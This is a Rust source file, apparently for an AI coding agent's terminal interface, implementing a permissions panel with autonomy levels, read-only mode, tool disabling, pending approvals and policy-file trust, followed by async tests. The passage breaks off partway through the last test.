//! chimera-tui::permissions — One place in chat to review and change permissions.
//!
//! Shows the saved project policy (autonomy, read-only, disabled tools) and the
//! pending approvals together. Every change is saved through the real policy
//! store, so the working agent applies it on its next tool call. Anything that
//! allows more access asks for an explicit confirmation first; narrowing takes
//! effect at once and every outcome is reported in the conversation.
//!
//! The project's `chimera-policy.json` is shown here too: its rules, whether
//! its allow rules are in force, and the step that puts them in force.

use crate::dialog::{Choice, Dialog};
use crate::message::{Message, SystemKind};
use anyhow::{Context, Result};
use chimera_core::approval::{display_value, ApprovalStore, Decision, PolicyStore, ProjectPolicy};
use chimera_core::policy_file::{self, Effect, LoadedPolicy, Review, POLICY_FILE};
use chimera_tools::{DefaultToolRouter, ToolDescriptor, ToolRouter};
use std::path::PathBuf;

use chimera_core::approval::AUTONOMY_LEVELS;

/// One pending action that waits for a decision.
struct PendingApproval {
    id: uuid::Uuid,
    tool: String,
    detail: String,
}

/// The saved policy, the real tool list and the open approvals, as last loaded.
struct PermissionsView {
    policy: ProjectPolicy,
    tools: Vec<ToolDescriptor>,
    pending: Vec<PendingApproval>,
    /// The project's policy file, or why it cannot be used.
    rules: std::result::Result<Option<LoadedPolicy>, String>,
}

/// Rules listed in the panel; a longer file says how many more it has.
const RULE_ROWS: usize = 40;

fn autonomy_rank(level: &str) -> Option<usize> {
    AUTONOMY_LEVELS.iter().position(|known| *known == level)
}

fn autonomy_detail(level: &str) -> &'static str {
    match level {
        "none" => "Stop every tool. Requests answer with words only.",
        "low" => "Every tool action needs its own approval.",
        "edits" => "File changes in the project run without asking; commands still need approval.",
        "high" => "File changes and sandboxed commands run without asking. Deny rules still apply.",
        _ => "File changes and commands need approval; lookups run on their own.",
    }
}

/// A permissions review that runs while the chat screen keeps drawing.
#[derive(Default)]
pub struct Permissions {
    root: Option<PathBuf>,
    plan: bool,
    view: Option<PermissionsView>,
    job: Option<tokio::task::JoinHandle<Result<PermissionsView>>>,
}

impl Permissions {
    /// Start loading the saved policy and show a waiting panel.
    pub fn open(&mut self, root: PathBuf, plan: bool) -> Dialog {
        let note = if plan {
            "Loading this project's permissions. This screen runs in plan mode; the saved policy below applies on top of it."
        } else {
            "Loading this project's permissions."
        };
        self.begin(root, plan, note)
    }

    fn begin(&mut self, root: PathBuf, plan: bool, note: &str) -> Dialog {
        self.cancel();
        self.root = Some(root.clone());
        self.plan = plan;
        self.job = Some(tokio::spawn(async move { Self::load(root).await }));
        Dialog::busy("Permissions", note)
    }

    /// The saved policy, every registered tool and the still-pending approvals.
    async fn load(root: PathBuf) -> Result<PermissionsView> {
        let policy = PolicyStore::new(root.clone()).get()?;
        let root_for_rules = root.clone();
        let mut tools = DefaultToolRouter::new(Some(root.clone())).list().await?;
        tools.sort_by(|a, b| a.name.cmp(&b.name));
        let mut pending = Vec::new();
        for row in ApprovalStore::new(root).list()? {
            if row.decision != Decision::Pending {
                continue;
            }
            pending.push(PendingApproval {
                id: row.id,
                tool: row.call.tool.clone(),
                detail: format!(
                    "{} · requested {} · expires {}",
                    display_value(row.call.args),
                    row.created_at.with_timezone(&chrono::Local).format("%H:%M"),
                    row.expires_at.with_timezone(&chrono::Local).format("%H:%M")
                ),
            });
        }
        let rules = policy_file::load(&root_for_rules).map_err(|error| format!("{error:#}"));
        Ok(PermissionsView {
            policy,
            tools,
            pending,
            rules,
        })
    }

    fn loaded(&self) -> Result<&PermissionsView> {
        self.view.as_ref().context(
            "The permissions list has not loaded yet. Wait a moment or reopen /permissions.",
        )
    }

    fn known_tool(&self, name: &str) -> Result<()> {
        let view = self.loaded()?;
        anyhow::ensure!(
            view.tools.iter().any(|tool| tool.name == name),
            "unknown tool: {name}"
        );
        Ok(())
    }

    fn rows(view: &PermissionsView) -> Vec<Choice> {
        let mut rows = Vec::new();
        for level in AUTONOMY_LEVELS {
            let current = view.policy.autonomy == level;
            let label = if current {
                format!("Autonomy: {level} — current")
            } else {
                format!("Autonomy: {level}")
            };
            let action = if autonomy_rank(level) > autonomy_rank(&view.policy.autonomy) {
                format!("permissions:ask-autonomy:{level}")
            } else {
                format!("permissions:set-autonomy:{level}")
            };
            rows.push(Choice::new(label, autonomy_detail(level), action));
        }
        if view.policy.read_only {
            rows.push(Choice::new(
                "Project read-only: on — writes are denied",
                "Select to allow file changes and commands again; it will ask to confirm.",
                "permissions:ask-readonly:off",
            ));
        } else {
            rows.push(Choice::new(
                "Project read-only: off",
                "Select to deny file changes and commands in this project.",
                "permissions:set-readonly:on",
            ));
        }
        Self::rule_rows(view, &mut rows);
        for tool in &view.tools {
            let disabled = view.policy.disabled_tools.contains(&tool.name);
            let (label, action) = if disabled {
                (
                    format!("{} — disabled", tool.name),
                    format!("permissions:ask-enable:{}", tool.name),
                )
            } else {
                (
                    format!("{} — enabled", tool.name),
                    format!("permissions:set-disable:{}", tool.name),
                )
            };
            let detail = if disabled {
                format!(
                    "{} Select to enable it again; it will ask to confirm.",
                    tool.description
                )
            } else {
                format!(
                    "{} Select to disable it for this project.",
                    tool.description
                )
            };
            rows.push(Choice::new(label, detail, action));
        }
        for waiting in &view.pending {
            rows.push(Choice::new(
                format!("Pending approval: {}", waiting.tool),
                format!("{} · Select to approve once or deny.", waiting.detail),
                format!("permissions:review:{}", waiting.id),
            ));
        }
        rows
    }

    /// The policy file: one summary row that carries the action, its limits,
    /// then each rule for reading.
    fn rule_rows(view: &PermissionsView, rows: &mut Vec<Choice>) {
        let loaded = match &view.rules {
            Err(error) => {
                rows.push(Choice::new(
                    "Policy file: cannot be used",
                    format!("{error}. Requests are refused until {POLICY_FILE} is fixed or removed. Select to load it again."),
                    "permissions:refresh",
                ));
                return;
            }
            Ok(None) => {
                rows.push(Choice::new(
                    "Policy file: none",
                    format!("Add {POLICY_FILE} to the project to keep allow and deny rules with your code. Select to load it again."),
                    "permissions:refresh",
                ));
                return;
            }
            Ok(Some(loaded)) => loaded,
        };
        let allow = loaded.file.allow_rules().count();
        let deny = loaded.file.deny_rules().count();
        let checks = loaded.file.gates.len();
        let hooks = loaded.file.hooks.count();
        let counts =
            format!("{allow} allow rule(s), {checks} completion check(s), {hooks} hook(s)");
        if loaded.file.needs_trust() && !loaded.trusted {
            rows.push(Choice::new(
                format!("Policy file: {counts} waiting for your review"),
                format!("They are not in force; {deny} deny rule(s) already apply. Select to review them; it will ask to confirm."),
                "permissions:ask-trust",
            ));
        } else if loaded.file.needs_trust() {
            rows.push(Choice::new(
                format!("Policy file: {counts} in force"),
                format!("{deny} deny rule(s) also apply. Select to stop applying them; deny rules stay."),
                "permissions:set-untrust",
            ));
        } else {
            rows.push(Choice::new(
                format!("Policy file: {deny} deny rule(s), no allow rules"),
                "Deny rules always apply. Select to load the file again.",
                "permissions:refresh",
            ));
        }
        let mut limits = Vec::new();
        if loaded.file.read_only {
            limits.push("project read-only".to_string());
        }
        if loaded.file.review == Review::Everything {
            limits.push("every action reviewed".to_string());
        }
        if !loaded.file.disabled_tools.is_empty() {
            limits.push(format!(
                "disabled: {}",
                loaded
                    .file
                    .disabled_tools
                    .iter()
                    .cloned()
                    .collect::<Vec<_>>()
                    .join(", ")
            ));
        }
        if !limits.is_empty() {
            rows.push(Choice::new(
                format!("Policy file limits: {}", limits.join("; ")),
                format!("Set in {POLICY_FILE} and applied on top of the saved settings. Change them in that file."),
                "permissions:back",
            ));
        }
        for (index, rule) in loaded.file.rules.iter().enumerate().take(RULE_ROWS) {
            let detail = match rule.effect {
                Effect::Deny => "Always applies. Nothing overrides a deny rule.",
                Effect::Allow if loaded.trusted => {
                    "In force: matching actions run without a prompt."
                }
                Effect::Allow => "Not in force until you review and trust this file.",
            };
            rows.push(Choice::new(
                format!("Rule {}: {}", index + 1, rule.describe()),
                detail,
                "permissions:back",
            ));
        }
        if loaded.file.rules.len() > RULE_ROWS {
            rows.push(Choice::new(
                format!(
                    "{} more rule(s) not listed",
                    loaded.file.rules.len() - RULE_ROWS
                ),
                format!("Open {POLICY_FILE} or run `chimera policy show` to read them all."),
                "permissions:back",
            ));
        }
        let commands = loaded.file.command_lines();
        for line in commands.iter().take(RULE_ROWS) {
            let mut title = line.clone();
            if let Some(first) = title.get_mut(0..1) {
                first.make_ascii_uppercase();
            }
            rows.push(Choice::new(
                title,
                if loaded.trusted {
                    "In force: CHIMERA runs this command itself, inside the sandbox."
                } else {
                    "Not in force until you review and trust this file."
                },
                "permissions:back",
            ));
        }
        if commands.len() > RULE_ROWS {
            rows.push(Choice::new(
                format!(
                    "{} more check(s) or hook(s) not listed",
                    commands.len() - RULE_ROWS
                ),
                format!("Open {POLICY_FILE} or run `chimera policy show` to read them all."),
                "permissions:back",
            ));
        }
    }

    fn note(view: &PermissionsView, plan: bool) -> String {
        let mode = if plan {
            "This screen runs in plan mode; the saved policy below applies on top of it. "
        } else {
            ""
        };
        let waiting = if view.pending.is_empty() {
            "No actions are waiting for approval.".to_string()
        } else {
            format!("{} action(s) waiting for approval.", view.pending.len())
        };
        format!(
            "{mode}Autonomy {} · project read-only {}. Type to search; Enter changes a row. Anything that allows more access asks first. {waiting}",
            view.policy.autonomy,
            if view.policy.read_only { "on" } else { "off" }
        )
    }

    fn main_view(&self) -> Dialog {
        match &self.view {
            Some(view) => Dialog::choices(
                "Permissions",
                &Self::note(view, self.plan),
                Self::rows(view),
            ),
            None => Dialog::busy("Permissions", "Loading this project's permissions."),
        }
    }

    /// Reload the saved state and repaint the overlay with what is really stored.
    async fn repaint(&mut self, dialog: &mut Option<Dialog>) -> Result<()> {
        let root = self
            .root
            .clone()
            .context("The permissions panel is not open. Use /permissions.")?;
        let view = Self::load(root).await?;
        self.view = Some(view);
        *dialog = Some(self.main_view());
        Ok(())
    }

    fn report(text: String, kind: SystemKind) -> Option<Message> {
        Some(Message::System { text, kind })
    }

    /// Save one policy change, repaint the overlay and return the chat report.
    async fn apply(
        &mut self,
        dialog: &mut Option<Dialog>,
        change: impl FnOnce(&mut ProjectPolicy) -> Result<()>,
    ) -> Result<ProjectPolicy> {
        let root = self
            .root
            .clone()
            .context("The permissions panel is not open. Use /permissions.")?;
        let saved = PolicyStore::new(root).change(change)?;
        self.repaint(dialog).await?;
        Ok(saved)
    }

    /// Abandon a running listing request. Safe when nothing is running.
    pub fn cancel(&mut self) {
        if let Some(job) = self.job.take() {
            job.abort();
        }
        self.root = None;
        self.plan = false;
        self.view = None;
    }

    /// Handle one confirmed overlay choice. `Ok(Some(message))` is a report to
    /// add to the conversation; the overlay stays open with the real saved state.
    pub async fn action(
        &mut self,
        action: &str,
        dialog: &mut Option<Dialog>,
    ) -> Result<Option<Message>> {
        let root = self
            .root
            .clone()
            .context("The permissions panel is not open. Use /permissions.")?;
        if action == "permissions:back" {
            *dialog = Some(self.main_view());
            return Ok(None);
        }
        if action == "permissions:refresh" {
            *dialog =
                Some(self.begin(root, self.plan, "Loading this project's permissions again."));
            return Ok(None);
        }
        if let Some(level) = action.strip_prefix("permissions:set-autonomy:") {
            let level = level.trim().to_lowercase();
            anyhow::ensure!(
                AUTONOMY_LEVELS.contains(&level.as_str()),
                "autonomy must be none, low, medium, edits or high"
            );
            let current = self.loaded()?.policy.autonomy.clone();
            if current == level {
                return Ok(Self::report(
                    format!("Autonomy is already {level}; nothing changed."),
                    SystemKind::Info,
                ));
            }
            let saved = self
                .apply(dialog, move |policy| {
                    policy.autonomy = level;
                    Ok(())
                })
                .await?;
            return Ok(Self::report(
                format!(
                    "Autonomy saved: {}. {}",
                    saved.autonomy,
                    autonomy_detail(&saved.autonomy)
                ),
                SystemKind::Success,
            ));
        }
        if let Some(level) = action.strip_prefix("permissions:ask-autonomy:") {
            let level = level.trim().to_lowercase();
            anyhow::ensure!(
                AUTONOMY_LEVELS.contains(&level.as_str()),
                "autonomy must be none, low, medium, edits or high"
            );
            let current = self.loaded()?.policy.autonomy.clone();
            anyhow::ensure!(
                level != current,
                "Autonomy is already {current}; nothing to confirm."
            );
            *dialog = Some(Dialog::choices(
                "Allow more autonomy",
                &format!(
                    "This project would allow {level}: {}. Esc keeps {current}.",
                    autonomy_detail(&level)
                ),
                vec![
                    Choice::new(
                        format!("Allow {level}"),
                        "Save this autonomy for the project.",
                        format!("permissions:set-autonomy:{level}"),
                    ),
                    Choice::new(
                        "Keep current permissions",
                        format!("Leave autonomy as {current}."),
                        "permissions:back",
                    ),
                ],
            ));
            return Ok(None);
        }
        if action == "permissions:ask-trust" {
            let view = self.loaded()?;
            let loaded = match &view.rules {
                Ok(Some(loaded)) => loaded,
                _ => anyhow::bail!("{POLICY_FILE} is not available. Reload the panel."),
            };
            let allow: Vec<String> = loaded
                .file
                .allow_rules()
                .map(|(index, rule)| format!("{}. {}", index + 1, rule.describe()))
                .collect();
            let commands = loaded.file.command_lines();
            anyhow::ensure!(
                loaded.file.needs_trust(),
                "{POLICY_FILE} has no allow rules, completion checks or hooks to review."
            );
            let listed = |items: &[String]| {
                let shown: Vec<String> = items.iter().take(12).cloned().collect();
                let more = if items.len() > shown.len() {
                    format!(
                        " …and {} more; run `chimera policy show` to read them all.",
                        items.len() - shown.len()
                    )
                } else {
                    String::new()
                };
                format!("{}.{more}", shown.join("  "))
            };
            let mut question = String::new();
            if !allow.is_empty() {
                question.push_str(&format!(
                    "These actions would run without asking; commands still run inside the sandbox: {} ",
                    listed(&allow)
                ));
            }
            if !commands.is_empty() {
                question.push_str(&format!(
                    "CHIMERA itself would run these commands, inside the sandbox, without asking: {} ",
                    listed(&commands)
                ));
            }
            *dialog = Some(Dialog::choices(
                "Trust policy file",
                &format!(
                    "{question}Any later change to {POLICY_FILE} withdraws this. Esc keeps things as they are."
                ),
                vec![
                    Choice::new(
                        "Keep these out of force",
                        "Leave the allow rules, completion checks and hooks out of force.",
                        "permissions:back",
                    ),
                    Choice::new(
                        format!(
                            "Trust {} allow rule(s), {} check(s), {} hook(s)",
                            allow.len(),
                            loaded.file.gates.len(),
                            loaded.file.hooks.count()
                        ),
                        "Put them in force for this exact version of the file.",
                        "permissions:set-trust",
                    ),
                ],
            ));
            return Ok(None);
        }
        if action == "permissions:set-trust" {
            // Trust the text that was shown; a file edited since then is refused.
            let text = match &self.loaded()?.rules {
                Ok(Some(loaded)) => loaded.text.clone(),
                _ => anyhow::bail!("{POLICY_FILE} is not available. Reload the panel."),
            };
            let trusted = policy_file::trust(&root, &text)?;
            self.repaint(dialog).await?;
            return Ok(Self::report(
                format!(
                    "Trusted {POLICY_FILE}: {} allow rule(s), {} completion check(s) and {} hook(s) are in force until the file changes.",
                    trusted.file.allow_rules().count(),
                    trusted.file.gates.len(),
                    trusted.file.hooks.count()
                ),
                SystemKind::Success,
            ));
        }
        if action == "permissions:set-untrust" {
            policy_file::revoke_trust(&root)?;
            self.repaint(dialog).await?;
            return Ok(Self::report(
                format!("The allow rules, completion checks and hooks in {POLICY_FILE} are no longer in force. Deny rules and limits still apply."),
                SystemKind::Success,
            ));
        }
        match action.strip_prefix("permissions:set-readonly:") {
            Some("on") => {
                anyhow::ensure!(
                    !self.loaded()?.policy.read_only,
                    "The project is already read-only; nothing changed."
                );
                let saved = self
                    .apply(dialog, |policy| {
                        policy.read_only = true;
                        Ok(())
                    })
                    .await?;
                return Ok(Self::report(
                    format!(
                        "Project read-only saved: {}. File changes and commands are denied until you change it back.",
                        if saved.read_only { "on" } else { "off" }
                    ),
                    SystemKind::Success,
                ));
            }
            Some("off") => {
                anyhow::ensure!(
                    self.loaded()?.policy.read_only,
                    "The project already allows changes; nothing changed."
                );
                let saved = self
                    .apply(dialog, |policy| {
                        policy.read_only = false;
                        Ok(())
                    })
                    .await?;
                return Ok(Self::report(
                    format!(
                        "Project read-only saved: {}. File changes and commands are allowed again; each still needs its approval when required.",
                        if saved.read_only { "on" } else { "off" }
                    ),
                    SystemKind::Success,
                ));
            }
            _ => {}
        }
        if action == "permissions:ask-readonly:off" {
            anyhow::ensure!(
                self.loaded()?.policy.read_only,
                "The project already allows changes; nothing to confirm."
            );
            *dialog = Some(Dialog::choices(
                "Allow changes again",
                "Turning read-only off lets the agent change files and run commands in this project again; each still needs its approval when required. Esc keeps the project read-only.",
                vec![
                    Choice::new(
                        "Allow changes",
                        "Save the wider permission for this project.",
                        "permissions:set-readonly:off",
                    ),
                    Choice::new(
                        "Keep the project read-only",
                        "Change nothing.",
                        "permissions:back",
                    ),
                ],
            ));
            return Ok(None);
        }
        if let Some(name) = action.strip_prefix("permissions:set-enable:") {
            self.known_tool(name)?;
            anyhow::ensure!(
                self.loaded()?.policy.disabled_tools.contains(name),
                "{name} is already enabled; nothing changed."
            );
            let owned = name.to_string();
            self.apply(dialog, move |policy| {
                policy.disabled_tools.remove(&owned);
                Ok(())
            })
            .await?;
            return Ok(Self::report(
                format!("{name} is enabled; normal action approvals still apply."),
                SystemKind::Success,
            ));
        }
        if let Some(name) = action.strip_prefix("permissions:ask-enable:") {
            self.known_tool(name)?;
            anyhow::ensure!(
                self.loaded()?.policy.disabled_tools.contains(name),
                "{name} is not disabled; nothing to confirm."
            );
            *dialog = Some(Dialog::choices(
                "Allow a disabled tool again",
                &format!(
                    "This project would allow the agent to call {name} again; normal action approvals still apply. Esc keeps it disabled."
                ),
                vec![
                    Choice::new(
                        format!("Allow {name}"),
                        "Save the wider permission for this project.",
                        format!("permissions:set-enable:{name}"),
                    ),
                    Choice::new(
                        "Keep it disabled",
                        "Change nothing.",
                        "permissions:back",
                    ),
                ],
            ));
            return Ok(None);
        }
        if let Some(name) = action.strip_prefix("permissions:set-disable:") {
            self.known_tool(name)?;
            anyhow::ensure!(
                !self.loaded()?.policy.disabled_tools.contains(name),
                "{name} is already disabled; nothing changed."
            );
            let owned = name.to_string();
            self.apply(dialog, move |policy| {
                policy.disabled_tools.insert(owned);
                Ok(())
            })
            .await?;
            return Ok(Self::report(
                format!("{name} is disabled; the agent cannot call it in this project."),
                SystemKind::Success,
            ));
        }
        if let Some(id) = action.strip_prefix("permissions:review:") {
            let id = uuid::Uuid::parse_str(id)
                .context("That approval could not be identified. Choose it from the list again.")?;
            let row = ApprovalStore::new(root).get(id)?;
            anyhow::ensure!(
                row.decision == Decision::Pending,
                "action is no longer pending: {:?}",
                row.decision
            );
            *dialog = Some(Dialog::choices(
                "Pending approval",
                &format!(
                    "Approve lets this exact action run once when its request rechecks the decision; deny refuses it. Esc keeps it waiting. {} {}",
                    row.call.tool, display_value(row.call.args)
                ),
                vec![
                    Choice::new(
                        format!("Approve {} once", row.call.tool),
                        "Allow this exact action to run.",
                        format!("permissions:approve:{}", row.id),
                    ),
                    Choice::new(
                        format!("Deny {} once", row.call.tool),
                        "Refuse this action; the request is told it was denied.",
                        format!("permissions:deny:{}", row.id),
                    ),
                    Choice::new(
                        "Keep waiting",
                        "Leave the decision for later.",
                        "permissions:back",
                    ),
                ],
            ));
            return Ok(None);
        }
        for (prefix, approved) in [("permissions:approve:", true), ("permissions:deny:", false)] {
            let Some(id) = action.strip_prefix(prefix) else {
                continue;
            };
            let id = uuid::Uuid::parse_str(id)
                .context("That approval could not be identified. Choose it from the list again.")?;
            let store = ApprovalStore::new(root.clone());
            let row = store.get(id)?;
            anyhow::ensure!(
                row.decision == Decision::Pending,
                "action is no longer pending: {:?}",
                row.decision
            );
            store.decide(id, approved)?;
            self.repaint(dialog).await?;
            return Ok(if approved {
                Self::report(
                    format!(
                        "Approved {} once. The request continues when it rechecks this decision; an approval that is never used expires.",
                        row.call.tool
                    ),
                    SystemKind::Success,
                )
            } else {
                Self::report(
                    format!(
                        "Denied {}. The request is told the action was refused.",
                        row.call.tool
                    ),
                    SystemKind::Info,
                )
            });
        }
        anyhow::bail!("That permissions choice is not offered anymore. Choose from the list.")
    }

    /// Move a finished listing request into the overlay.
    pub async fn poll(&mut self, dialog: &mut Option<Dialog>) {
        if !self.job.as_ref().is_some_and(|job| job.is_finished()) {
            return;
        }
        let Some(job) = self.job.take() else { return };
        let result = job.await.unwrap_or_else(|_| {
            Err(anyhow::anyhow!(
                "The permissions list stopped loading. Try again."
            ))
        });
        match result {
            Ok(view) => {
                self.view = Some(view);
                *dialog = Some(self.main_view());
            }
            Err(error) => {
                *dialog = Some(Dialog::choices(
                    "Permissions",
                    &error.to_string(),
                    vec![Choice::new(
                        "Try again",
                        "Reload the saved policy and pending approvals.",
                        "permissions:refresh",
                    )],
                ));
            }
        }
    }
}

impl Drop for Permissions {
    fn drop(&mut self) {
        self.cancel();
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::dialog::{Body, Outcome};
    use crossterm::event::{KeyCode, KeyEvent, KeyModifiers};
    use std::sync::atomic::{AtomicUsize, Ordering};

    fn temp_root() -> PathBuf {
        static COUNTER: AtomicUsize = AtomicUsize::new(0);
        let root = std::env::temp_dir().join(format!(
            "chimera-permissions-test-{}-{}",
            std::process::id(),
            COUNTER.fetch_add(1, Ordering::Relaxed)
        ));
        std::fs::create_dir_all(&root).unwrap();
        root
    }

    fn rows(dialog: &Dialog) -> Vec<(String, String, String)> {
        match &dialog.body {
            Body::Choices { rows, .. } => rows
                .iter()
                .map(|row| (row.label.clone(), row.detail.clone(), row.action.clone()))
                .collect(),
            _ => Vec::new(),
        }
    }

    fn labels(dialog: &Dialog) -> Vec<String> {
        rows(dialog)
            .into_iter()
            .map(|(label, _, _)| label)
            .collect()
    }

    async fn wait_for_choices(permissions: &mut Permissions, dialog: &mut Option<Dialog>) {
        for _ in 0..500 {
            permissions.poll(dialog).await;
            if matches!(dialog.as_ref().map(|d| &d.body), Some(Body::Choices { .. })) {
                return;
            }
            tokio::time::sleep(std::time::Duration::from_millis(5)).await;
        }
        panic!("the permissions listing never finished");
    }

    async fn stored(root: &std::path::Path) -> ProjectPolicy {
        PolicyStore::new(root.to_path_buf()).get().unwrap()
    }

    async fn request_approval(root: &std::path::Path, tool: &str) -> uuid::Uuid {
        ApprovalStore::new(root.to_path_buf())
            .request(
                uuid::Uuid::new_v4(),
                chimera_tools::ToolCall {
                    tool: tool.into(),
                    args: serde_json::json!({"path": "answer.txt", "content": "yes"}),
                    world: None,
                    requested_by: uuid::Uuid::new_v4(),
                },
                std::time::Duration::from_secs(60),
            )
            .unwrap()
            .id
    }

    #[tokio::test]
    async fn the_overlay_reflects_current_mode_disabled_tools_and_pending() {
        let root = temp_root();
        PolicyStore::new(root.clone())
            .change(|policy| {
                policy.autonomy = "low".into();
                policy.disabled_tools.insert("bash".into());
                Ok(())
            })
            .unwrap();
        let waiting = request_approval(&root, "write_file").await;
        let mut permissions = Permissions::default();
        let mut dialog = Some(permissions.open(root.clone(), true));
        assert!(matches!(dialog.as_ref().map(|d| &d.body), Some(Body::Busy)));
        wait_for_choices(&mut permissions, &mut dialog).await;
        let dialog = dialog.as_ref().unwrap();
        assert!(dialog.note.contains("plan mode"));
        let shown = labels(dialog);
        assert!(shown.contains(&"Autonomy: low — current".to_string()));
        assert!(shown.contains(&"Autonomy: medium".to_string()));
        assert!(shown.contains(&"Project read-only: off".to_string()));
        assert!(shown.contains(&"bash — disabled".to_string()));
        assert!(shown.contains(&"write_file — enabled".to_string()));
        assert!(shown.contains(&"read_file — enabled".to_string()));
        assert!(shown
            .iter()
            .any(|label| label == "Pending approval: write_file"));
        assert!(rows(dialog)
            .iter()
            .any(|(_, _, action)| action == &format!("permissions:review:{waiting}")));
        // The current autonomy row is offered through the apply action; a wider
        // row goes through the confirmation first.
        let actions: Vec<_> = rows(dialog).into_iter().map(|(_, _, a)| a).collect();
        assert!(actions.contains(&"permissions:set-autonomy:none".to_string()));
        assert!(actions.contains(&"permissions:ask-autonomy:medium".to_string()));
        let _ = std::fs::remove_dir_all(&root);
    }

    #[tokio::test]
    async fn toggling_a_tool_persists_and_is_visible_on_reopen() {
        let root = temp_root();
        let mut permissions = Permissions::default();
        let mut dialog = Some(permissions.open(root.clone(), false));
        wait_for_choices(&mut permissions, &mut dialog).await;
        let report = permissions
            .action("permissions:set-disable:bash", &mut dialog)
            .await
            .unwrap()
            .expect("a disabling reports into the conversation");
        assert!(report_text(&report).contains("bash is disabled"));
        assert!(stored(&root).await.disabled_tools.contains("bash"));
        let shown = labels(dialog.as_ref().unwrap());
        assert!(shown.contains(&"bash — disabled".to_string()));
        // Reopening loads the persisted state from disk.
        let mut permissions = Permissions::default();
        let mut dialog = Some(permissions.open(root.clone(), false));
        wait_for_choices(&mut permissions, &mut dialog).await;
        assert!(labels(dialog.as_ref().unwrap()).contains(&"bash — disabled".to_string()));
        // Enabling is widening: it must ask before it changes anything.
        permissions
            .action("permissions:ask-enable:bash", &mut dialog)
            .await
            .unwrap();
        assert!(stored(&root).await.disabled_tools.contains("bash"));
        let actions: Vec<_> = rows(dialog.as_ref().unwrap())
            .into_iter()
            .map(|(_, _, action)| action)
            .collect();
        assert!(actions.contains(&"permissions:set-enable:bash".to_string()));
        permissions
            .action("permissions:set-enable:bash", &mut dialog)
            .await
            .unwrap();
        assert!(!stored(&root).await.disabled_tools.contains("bash"));
        assert!(labels(dialog.as_ref().unwrap()).contains(&"bash — enabled".to_string()));
        let _ = std::fs::remove_dir_all(&root);
    }

    fn report_text(message: &Message) -> String {
        match message {
            Message::System { text, .. } => text.clone(),
            other => panic!("expected a system message, got {other:?}"),
        }
    }

    #[tokio::test]
    async fn a_pending_approval_can_be_approved_and_denied_through_the_overlay() {
        let root = temp_root();
        let denied = request_approval(&root, "write_file").await;
        let mut permissions = Permissions::default();
        let mut dialog = Some(permissions.open(root.clone(), false));
        wait_for_choices(&mut permissions, &mut dialog).await;
        permissions
            .action(&format!("permissions:review:{denied}"), &mut dialog)
            .await
            .unwrap();
        let report = permissions
            .action(&format!("permissions:deny:{denied}"), &mut dialog)
            .await
            .unwrap()
            .expect("a denial reports into the conversation");
        assert!(report_text(&report).contains("Denied write_file"));
        let store = ApprovalStore::new(root.clone());
        assert_eq!(store.get(denied).unwrap().decision, Decision::Denied);
        let approved = request_approval(&root, "edit_file").await;
        permissions
            .action(&format!("permissions:review:{approved}"), &mut dialog)
            .await
            .unwrap();
        permissions
            .action(&format!("permissions:approve:{approved}"), &mut dialog)
            .await
            .unwrap();
        assert_eq!(store.get(approved).unwrap().decision, Decision::Approved);
        // The decided approvals leave the pending list.
        assert!(!labels(dialog.as_ref().unwrap())
            .iter()
            .any(|label| label.contains("Pending approval")));
        let _ = std::fs::remove_dir_all(&root);
    }

    #[tokio::test]
    async fn an_unknown_tool_or_mode_is_refused_and_changes_nothing() {
        let root = temp_root();
        let mut permissions = Permissions::default();
        let mut dialog = Some(permissions.open(root.clone(), false));
        wait_for_choices(&mut permissions, &mut dialog).await;
        for action in [
            "permissions:set-autonomy:full",
            "permissions:ask-autonomy:banana",
            "permissions:set-disable:no-such-tool",
            "permissions:set-enable:no-such-tool",
            "permissions:set-readonly:sideways",
        ] {
            let error = permissions
                .action(action, &mut dialog)
                .await
                .expect_err("an invalid choice must be refused");
            assert!(
                error.to_string().contains("unknown tool")
                    || error
                        .to_string()
                        .contains("none, low, medium, edits or high")
                    || error.to_string().contains("not offered"),
                "user-facing refusal for {action}: {error}"
            );
            assert!(dialog.is_some());
        }
        let policy = stored(&root).await;
        assert_eq!(policy.autonomy, "medium");
        assert!(!policy.read_only);
        assert!(policy.disabled_tools.is_empty());
        let _ = std::fs::remove_dir_all(&root);
    }

    #[tokio::test]
    async fn narrowing_applies_at_once_and_widening_needs_a_confirmation() {
        let root = temp_root();
        let mut permissions = Permissions::default();
        let mut dialog = Some(permissions.open(root.clone(), false));
        wait_for_choices(&mut permissions, &mut dialog).await;
        // Narrowing to none applies straight away.
        let report = permissions
            .action("permissions:set-autonomy:none", &mut dialog)
            .await
            .unwrap()
            .unwrap();
        assert!(report_text(&report).contains("Autonomy saved: none"));
        assert_eq!(stored(&root).await.autonomy, "none");
        // Widening back to medium asks first and stores nothing yet.
        permissions
            .action("permissions:ask-autonomy:medium", &mut dialog)
            .await
            .unwrap();
        assert_eq!(stored(&root).await.autonomy, "none");
        let note = &dialog.as_ref().unwrap().note;
        assert!(note.contains("would allow medium"));
        permissions
            .action("permissions:set-autonomy:medium", &mut dialog)
            .await
            .unwrap();
        assert_eq!(stored(&root).await.autonomy, "medium");
        // An equal choice is an honest no-op.
        let report = permissions
            .action("permissions:set-autonomy:medium", &mut dialog)
            .await
            .unwrap()
            .unwrap();
        assert!(report_text(&report).contains("already medium"));
        // Read-only on is narrowing; off is widening and asks first.
        permissions
            .action("permissions:set-readonly:on", &mut dialog)
            .await
            .unwrap();
        assert!(stored(&root).await.read_only);
        permissions
            .action("permissions:ask-readonly:off", &mut dialog)
            .await
            .unwrap();
        assert!(stored(&root).await.read_only);
        permissions
            .action("permissions:set-readonly:off", &mut dialog)
            .await
            .unwrap();
        assert!(!stored(&root).await.read_only);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[tokio::test]
    async fn the_policy_file_is_listed_and_its_allow_rules_need_a_confirmed_trust() {
        let root = temp_root();
        let mut permissions = Permissions::default();
        let mut dialog = Some(permissions.open(root.clone(), false));
        wait_for_choices(&mut permissions, &mut dialog).await;
        assert!(labels(dialog.as_ref().unwrap()).contains(&"Policy file: none".to_string()));

        let text = r#"{"version":1,"review":"everything","rules":[
            {"effect":"deny","tool":"bash","command":"git push *","reason":"pushes are done by hand"},
            {"effect":"allow","tool":"bash","command":"cargo test *"}],
            "gates":[{"name":"tests","command":"cargo test --workspace"}],
            "hooks":{"after_tool":[{"tool":"write_file","command":"cargo fmt --check"}]}}"#;
        std::fs::write(root.join(POLICY_FILE), text).unwrap();
        permissions
            .action("permissions:refresh", &mut dialog)
            .await
            .unwrap();
        wait_for_choices(&mut permissions, &mut dialog).await;
        let listed = rows(dialog.as_ref().unwrap());
        let find = |start: &str| {
            listed
                .iter()
                .find(|(label, _, _)| label.starts_with(start))
                .cloned()
                .unwrap()
        };
